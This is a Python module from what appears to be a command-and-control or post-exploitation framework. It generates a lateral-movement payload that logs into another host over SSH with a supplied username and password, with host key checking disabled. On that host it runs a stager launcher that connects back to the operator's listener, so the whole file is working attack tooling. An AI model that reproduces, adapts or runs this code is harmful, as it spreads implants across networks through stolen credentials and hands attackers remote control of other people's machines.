from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        login = context.params["Login"]
        password = context.params["Password"]
        listener_name = context.params["Listener"]
        user_agent = context.params["UserAgent"]

        # generate the launcher code
        launcher = context.main_menu.stagergenv2.generate_launcher(
            listener_name,
            language="python",
            user_agent=user_agent,
        )
        launcher = launcher.replace("'", "\\'")
        launcher = launcher.replace('"', '\\"')
        if launcher == "":
            raise ModuleValidationException("Error in launcher command generation.")
        return ModuleResult(
            data=f"""
import os
import pty

def wall(host, pw):
    import os,pty
    pid, fd = pty.fork()
    if pid == 0:
        os.execvp('ssh', ['ssh', '-o StrictHostKeyChecking=no', host, '{launcher}'])
        os._exit(1)

    os.read(fd, 1024)
    os.write(fd, '\\n' + pw + '\\n')

    result = []
    while True:
        try:
            data = os.read(fd, 1024)
            if data[:8] == "Password" and data[-1:] == ":":
                os.write(fd, pw + '\\n')

        except OSError:
            break
        if not data:
            break
        result.append(data)
    pid, status = os.waitpid(pid, 0)
    return status, ''.join(result)

status, output = wall('{login}','{password}')
print(status)
print(output)

"""
        )
